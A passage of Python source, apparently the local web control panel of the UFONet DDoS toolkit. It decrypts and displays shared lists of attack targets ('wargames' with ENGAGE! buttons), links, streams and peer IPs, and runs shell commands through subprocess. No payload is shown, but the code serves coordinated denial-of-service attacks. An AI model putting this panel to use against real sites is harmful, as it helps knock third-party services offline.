                    except (ValueError, IndexError, KeyError, AttributeError, TypeError): # discarding errors also on panel
                        wargames_creation = now
                        wargames_estimated = now
                    if wargames_target == "KEY?": # allow to discard unencrypted wargames
                        wargames_creation = now
                        wargames_estimated = now
                    if (now >= wargames_estimated) == False: # change flag color when time is out
                        time_now = time.mktime(now)
                        time_estimated = time.mktime(wargames_estimated)
                        wargames_eta = (time_estimated - time_now)
                        hours, rem = divmod(wargames_eta, 3600)
                        minutes, seconds = divmod(rem, 60)
                        if "!!!" in wargames_target_joined:
                            status = "JOINED!"
                            wargames_status = "<font color='cyan'>"+status+"</font>"
                            if wargames_join_flag == True:
                                wargames_join = "<button id="+str(wargames_id)+" title='Cancel this battle...' onclick=JobCancel('"+str(wargames_id)+"')>CANCEL</button>"
                            else: 
                                wargames_join = "KEY?" # present but with a different crypto-key
                            wargames_eta = "<font color='cyan'>{:0>2}h {:0>2}m {:02}s</font>".format(int(hours),int(minutes),int(seconds))
                            wargames_estimated = strftime("%d-%m-%Y %H:%M:%S", wargames_estimated)
                            time_flag = "<font color='cyan'>"+str(wargames_estimated)+"</font>"
                            wargames_creation = strftime("%d-%m-%Y %H:%M:%S", wargames_creation)
                            creation_flag = "<font color='cyan'>"+str(wargames_creation)+"</font>"
                        else:
                            status = "-ONGOING-"
                            wargames_status = "<font color='orange'>"+status+"</font>"
                            if wargames_join_flag == True:
                                wargames_join = "<button id="+str(wargames_id)+" title='Join this battle...' onclick=JobAdd('"+str(wargames_id)+"')>ENGAGE!</button>"
                            else: 
                                wargames_join = "KEY?" # present but with a different crypto-key
                            wargames_eta = "<font color='orange'>{:0>2}h {:0>2}m {:02}s</font>".format(int(hours),int(minutes),int(seconds))
                            wargames_estimated = strftime("%d-%m-%Y %H:%M:%S", wargames_estimated)
                            time_flag = "<font color='orange'>"+str(wargames_estimated)+"</font>"
                            wargames_creation = strftime("%d-%m-%Y %H:%M:%S", wargames_creation)
                            creation_flag = "<font color='orange'>"+str(wargames_creation)+"</font>"
                    else:
                        wargames_estimated = strftime("%d-%m-%Y %H:%M:%S", wargames_estimated)
                        time_flag = "<font color='red'><s>"+str(wargames_estimated)+"</s></font>"
                        wargames_creation = strftime("%d-%m-%Y %H:%M:%S", wargames_creation)
                        creation_flag = "<font color='red'>"+str(wargames_creation)+"</font>"
                        wargames_join = "<button id="+str(wargames_id)+" title='Remove this battle...' onclick=JobRemove('"+str(wargames_id)+"')>REMOVE</button>"
                        wargames_eta = "<font color='red'>OUT-OF-TIME</font>"
                        status = "-CLOSED-"
                        wargames_status = "<font color='red'>"+status+"</font>"
                    wargames_table += "<tr><td align='center'>"+creation_flag+"</td><td align='center'><a href='http://"+str(wargames_target)+"' target='_blank'>"+str(wargames_target)+"</a></td><td align='center'>"+time_flag+"</td><td align='center'>"+wargames_eta+"</td><td align='center'>"+wargames_join+"</td><td align='center'>"+wargames_status+"</td></tr>"
                    wargames_id = wargames_id + 1
                wargames_table += "</table><br>"
                f.write(wargames_table)
                f.write(end_mark)
                f.close()
        if page == "/cmd_decrypt_wargames_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_wargames_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_links":
            self.pages["/cmd_decrypt_links"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                link_deckey = pGet["link_deckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                link_deckey = ""
            end_mark = "[Info] [AI] End of decryption."
            if link_deckey != "": # links decryption
                nodec_text = "This LINK cannot be solved with that KEY..."
                links_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><a id='filter_creation' style='color:red;text-decoration:underline red;' onclick=javascript:LinkFilter('creation','"+str(link_deckey)+"');>CREATION:</a></td><td align='center'><a id='filter_topic' style='color:red;text-decoration:underline red;' onclick=javascript:LinkFilter('topic','"+str(link_deckey)+"')>TOPIC:</a></td><td align='center'><a id='filter_url' style='color:red;text-decoration:underline red;' onclick=javascript:LinkFilter('url','"+str(link_deckey)+"')>URL:</a></td></tr>"
                f = open("/tmp/out", "w")
                self.list_links_rev = reversed(self.list_links) # order by DESC
                for m in self.list_links_rev: # list = creation, topic, url
                    if links_msg_sep in m:
                        m = m.split(links_msg_sep)
                        link_creation = m[0] # creation date
                        self.decrypt(link_deckey, link_creation)
                        if self.decryptedtext:
                            link_creation = self.decryptedtext
                        else:
                            link_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        link_url = m[1] # url
                        self.decrypt(link_deckey, link_url)
                        if self.decryptedtext:
                            link_url = self.decryptedtext
                            if link_url.startswith("www."):
                                link_url = link_url.replace("www.","")
                        else:
                            link_url = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        link_topic = m[2] # topic
                        self.decrypt(link_deckey, link_topic)
                        if self.decryptedtext:
                            link_topic = self.decryptedtext
                        else:
                            link_topic = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                    else:
                        link_creation = nodec_text
                        link_url = nodec_text
                        link_topic = nodec_text
                    if link_creation == nodec_text:
                        links_table += "<tr><td align='center'>KEY?</td><td align='center'>"+nodec_text+"</td><td align='center'>KEY?</td></tr>"
                    else:
                        links_table += "<tr><td align='center'>"+link_creation+"</td><td align='center'>"+link_topic+"</td><td align='center'><a href='"+str(link_url)+"' target='_blank'>"+str(link_url)+"</a></td></tr>"
                links_table += "</table><br>"
                f.write(links_table)
                f.write(end_mark)
                f.close()
        if page == "/cmd_decrypt_links_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_links_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_streams":
            self.pages["/cmd_decrypt_streams"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                stream_deckey = pGet["stream_deckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                stream_deckey = ""
            end_mark = "[Info] [AI] End of decryption."
            if stream_deckey != "": # streams decryption
                nodec_text = "This STREAM cannot be solved with that KEY..."
                streams_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><a id='filter_creation' style='color:red;text-decoration:underline red;' onclick=javascript:StreamFilter('creation','"+str(stream_deckey)+"');>CREATION:</a></td><td align='center'><a id='filter_topic' style='color:red;text-decoration:underline red;' onclick=javascript:StreamFilter('topic','"+str(stream_deckey)+"')>TOPIC:</a></td><td align='center'><a id='filter_url' style='color:red;text-decoration:underline red;' onclick=javascript:StreamFilter('url','"+str(stream_deckey)+"')>STREAM:</a></td><td align='center'>VIDEO:</td></tr>"
                f = open("/tmp/out", "w")
                self.list_streams_rev = reversed(self.list_streams) # order by DESC
                stream_num = 0 
                for m in self.list_streams_rev: # list = creation, topic, url
                    if streams_msg_sep in m:
                        m = m.split(streams_msg_sep)
                        stream_creation = m[0] # creation date
                        self.decrypt(stream_deckey, stream_creation)
                        if self.decryptedtext:
                            stream_creation = self.decryptedtext
                        else:
                            stream_creation = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_url = m[1] # url
                        self.decrypt(stream_deckey, stream_url)
                        if self.decryptedtext:
                            stream_url = self.decryptedtext
                            if stream_url.startswith("www."):
                                stream_url = stream_url.replace("www.","")
                        else:
                            stream_url = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_topic = m[2] # topic
                        self.decrypt(stream_deckey, stream_topic)
                        if self.decryptedtext:
                            stream_topic = self.decryptedtext
                        else:
                            stream_topic = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        stream_id = str(stream_url.split("v=")[1]) # extract (Youtube) VideoID
                        stream_num = stream_num + 1
                    else:
                        stream_creation = nodec_text
                        stream_url = nodec_text
                        stream_topic = nodec_text
                        stream_id = None
                    if stream_creation == nodec_text:
                        streams_table += "<tr><td align='center'>KEY?</td><td align='center'>"+nodec_text+"</td><td align='center'>KEY?</td><td align='center'>KEY?</td></tr>"
                    else:
                        streams_table += "<tr><td align='center'>"+stream_creation+"</td><td align='center'>"+stream_topic+"</td><td align='center'><a href='"+str(stream_url)+"' target='_blank'>"+str(stream_url)+"</a></td><td align='center'><button id='play_button_"+str(stream_num)+"' value='"+str(stream_id)+"' onclick='PlayStream("+str(stream_num)+");return false;'>PLAY!</button><div id='video_"+str(stream_num)+"'></div></td></tr>"
                streams_table += "</table><br>"
                f.write(streams_table)
                f.write(end_mark)
                f.close()
        if page == "/cmd_decrypt_streams_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_streams_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_tv":
            self.pages["/cmd_decrypt_tv"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                tv_deckey = pGet["tv_deckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                tv_deckey = ""
            end_mark = "[Info] [AI] End of decryption."
            if tv_deckey != "": # tv decryption
                nodec_text = "*** [This TV.PEER cannot be solved with that KEY...]"
                self.playlist = []
                self.list_tv_rev = reversed(self.list_tv) # order by DESC
                if self.list_tv:
                    tv_table = '<table cellpadding="35" cellspacing="35" border="1"><tr><td><u>PLAYLIST:</u><br><br><ul>'
                else:
                    tv_table = '<table border="0"><tr><td>Never connected to any feed...</u><ul>'
                f = open("/tmp/out", "w")
                tv_num = 0
                self.playing_title = ""
                for n in self.list_tv_rev: # list = url
                    url_tv = n # url
                    try:
                        self.decrypt(tv_deckey, url_tv)
                        if self.decryptedtext:
                            url_tv = self.decryptedtext
                            if url_tv != "1": # black magic!
                                self.playlist.append(url_tv)
                            else:
                                url_tv = nodec_text
                        else:
                            url_tv = nodec_text
                    except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                        url_tv = nodec_text
                    self.decryptedtext = "" # clean decryptedtext buffer
                    if url_tv != nodec_text:
                        if url_tv.endswith(".ogv"): # remote .ogv
                            o = urlparse(url_tv)
                            start = '/'
                            end = '.ogv'
                            s = o.path
                            r = re.compile(start+'(.*?)'+end)
                            m = r.search(s)
                            if m:
                                self.playing_title = m.group(1).split("/")[1]
                        tv_table += "<table><tr><td>[<a href='#' onclick=PlayTV('"+str(url_tv)+"')>PLAY!</a>]</td><td><a href='"+str(url_tv)+"' target='_blank'>"+str(self.playing_title)+"</a></td></tr></table>"
                    else:
                        tv_table +="<li>"+str(nodec_text)+"</li>"
                if self.playlist: # random play one video from playlist | autostart - controls - preload - allowfullscreen
                    playlist_now = random.choice(self.playlist)
                    if playlist_now.endswith(".ogv"): # remote .ogv
                        o = urlparse(playlist_now)
                        start = '/'
                        end = '.ogv'
                        s = o.path
                        r = re.compile(start+'(.*?)'+end)
                        m = r.search(s)
                        if m:
                            self.playing_title_now = m.group(1).split("/")[1]
                        tv_table += "</ul></td></tr><tr><td><u>WATCHING:</u> <a id='tv_a' href='"+str(playlist_now)+"' target='_blank'><label id='tv_p'>"+str(self.playing_title_now)+"</label></a><br><br><video id='player' controls width='100%' height='480' preload='auto' autoplay><source id='tv_stream_source' src='"+str(playlist_now)+"' type='video/ogg' />Sorry, your browser doesn’t support HTML5 media.</video></td></tr></table><br>"
                else:
                    tv_table += "</ul></td></tr></table><br>"
                f.write(tv_table)
                f.write(end_mark)
                f.close()
        if page == "/cmd_decrypt_tv_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_tv_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/cmd_decrypt_globalnet":
            self.pages["/cmd_decrypt_globalnet"] = "<pre>Waiting for decrypting results...</pre>"
            try:
                globalnet_deckey = pGet["globalnet_deckey"]
            except (ValueError, IndexError, KeyError, AttributeError, TypeError):
                globalnet_deckey = ""
            end_mark = "[Info] [AI] End of decryption."
            if globalnet_deckey != "": # globalnet decryption
                nodec_text = "KEY?"
                globalnet_table = "<table cellpadding='5' cellspacing='5' border='1'><tr><td align='center'><a id='filter_owner' style='color:red;text-decoration:underline red;' onclick=javascript:GlobalnetFilter('owner',"+jsq(globalnet_deckey)+");>OWNER:</a></td><td align='center'><a id='filter_comment' style='color:red;text-decoration:underline red;' onclick=javascript:GlobalnetFilter('comment',"+jsq(globalnet_deckey)+")>COMMENT:</a></td><td align='center'><a id='filter_warp' style='color:red;text-decoration:underline red;' onclick=javascript:GlobalnetFilter('warp',"+jsq(globalnet_deckey)+")>WARPING:</a></td><td align='center'><a id='filter_ip' style='color:red;text-decoration:underline red;' onclick=javascript:GlobalnetFilter('ip',"+jsq(globalnet_deckey)+")>IP:</a></td></tr>"
                f = open("/tmp/out", "w")
                self.list_globalnet_rev = reversed(self.list_globalnet) # order by DESC
                blackhole_ip_list = [] # used to check for repetitions
                for m in self.list_globalnet_rev: # list = owner, comment, warping, ip
                    if globalnet_msg_sep in m:
                        m = m.split(globalnet_msg_sep)
                        globalnet_owner = m[0] # owner
                        self.decrypt(globalnet_deckey, globalnet_owner)
                        if self.decryptedtext:
                            globalnet_owner = self.decryptedtext
                        else:
                            globalnet_owner = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_comment = m[1] # comment
                        self.decrypt(globalnet_deckey, globalnet_comment)
                        if self.decryptedtext:
                            globalnet_comment = self.decryptedtext
                        else:
                            globalnet_comment = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_warp = m[2] # warp
                        self.decrypt(globalnet_deckey, globalnet_warp)
                        if self.decryptedtext:
                            globalnet_warp = self.decryptedtext
                        else:
                            globalnet_warp = nodec_text
                        if globalnet_warp == "OFF":
                            warp_color = "pink" 
                        elif globalnet_warp == "ON1":
                            warp_color = "orange"
                        else: # ON2
                            warp_color = "blue"
                        self.decryptedtext = "" # clean decryptedtext buffer
                        globalnet_ip = m[3] # ip
                        self.decrypt(globalnet_deckey, globalnet_ip)
                        if self.decryptedtext:
                            globalnet_ip = self.decryptedtext
                        else:
                            globalnet_ip = nodec_text
                        self.decryptedtext = "" # clean decryptedtext buffer
                        if globalnet_ip not in blackhole_ip_list:
                            blackhole_ip_list.append(globalnet_ip)
                            globalnet_table += "<tr><td align='center'>"+str(globalnet_owner)+"</td><td align='center'>"+str(globalnet_comment)+"</td><td align='center'><font color="+warp_color+">"+str(globalnet_warp)+"</font></td><td align='center'><font color="+warp_color+">"+str(globalnet_ip)+"</font></td></tr>"
                globalnet_table += "</table><br>"
                f.write(globalnet_table)
                f.write(end_mark)
                f.close()
        if page == "/cmd_decrypt_globalnet_update":
            if not os.path.exists('/tmp/out'):
                open('/tmp/out', 'w').close()
            with open('/tmp/out', 'r', errors='replace') as f:
                self.pages["/cmd_decrypt_globalnet_update"] = "<pre>"+f.read()+"<pre>"
        if page == "/blackholes":
            self.pages["/blackholes"] = self.html_blackholes()
        if page == "/requests":
            if pGet=={}:
                self.pages["/requests"] = self.html_requests()
            else:
                self.save_cfg(pGet)
                self.pages["/requests"] = self.html_request_submit()
        if page == "/abduction":
            self.pages["/abduction"] = self.html_abduction()
        if page == "/stats":
            self.pages["/stats"] = self.html_stats()
        if page == "/wormhole":
            self.pages["/wormhole"] = self.pages["/header"] + "<iframe height='100%' width='100%' src='https://web.libera.chat/?channel=%23UFONet'>"
        ctype = "text/html"
        if page.find(".js") != -1:
            ctype = "application/javascript"
        elif page.find(".txt") != -1:
            ctype = "text/plain"
        elif page.find(".ico") != -1:
            ctype = "image/x-icon"
        elif page.find(".png") != -1:
            ctype = "image/png"
        elif page.find(".css") != -1:
            ctype = "text/css"
        if page in self.pages:
            return dict(run=runcmd, code="200 OK", html=self.pages[page], ctype=ctype)
        return dict(run=runcmd, code="404 Error", html="404 Error<br><br>Page not found...", ctype=ctype)

class Command(object):
    def __init__(self, cmd):
        self.cmd = cmd
        self.process = None

    def run(self, timeout):
        def target():
            self.process = subprocess.Popen(self.cmd, shell=True)
        thread = threading.Thread(target=target)
        thread.start()
        thread.join(timeout)
        if thread.is_alive():
            self.process.terminate()
            thread.join()

if __name__ == "__main__":
    webbrowser.open('http://127.0.0.1:9999', new=1)
    tcpsock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    tcpsock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    tcpsock.bind((host, port))
    while True:
        tcpsock.listen(4)
        (clientsock, (ip, c_port)) = tcpsock.accept()
        newthread = ClientThread(ip, c_port, clientsock)
        newthread.start()
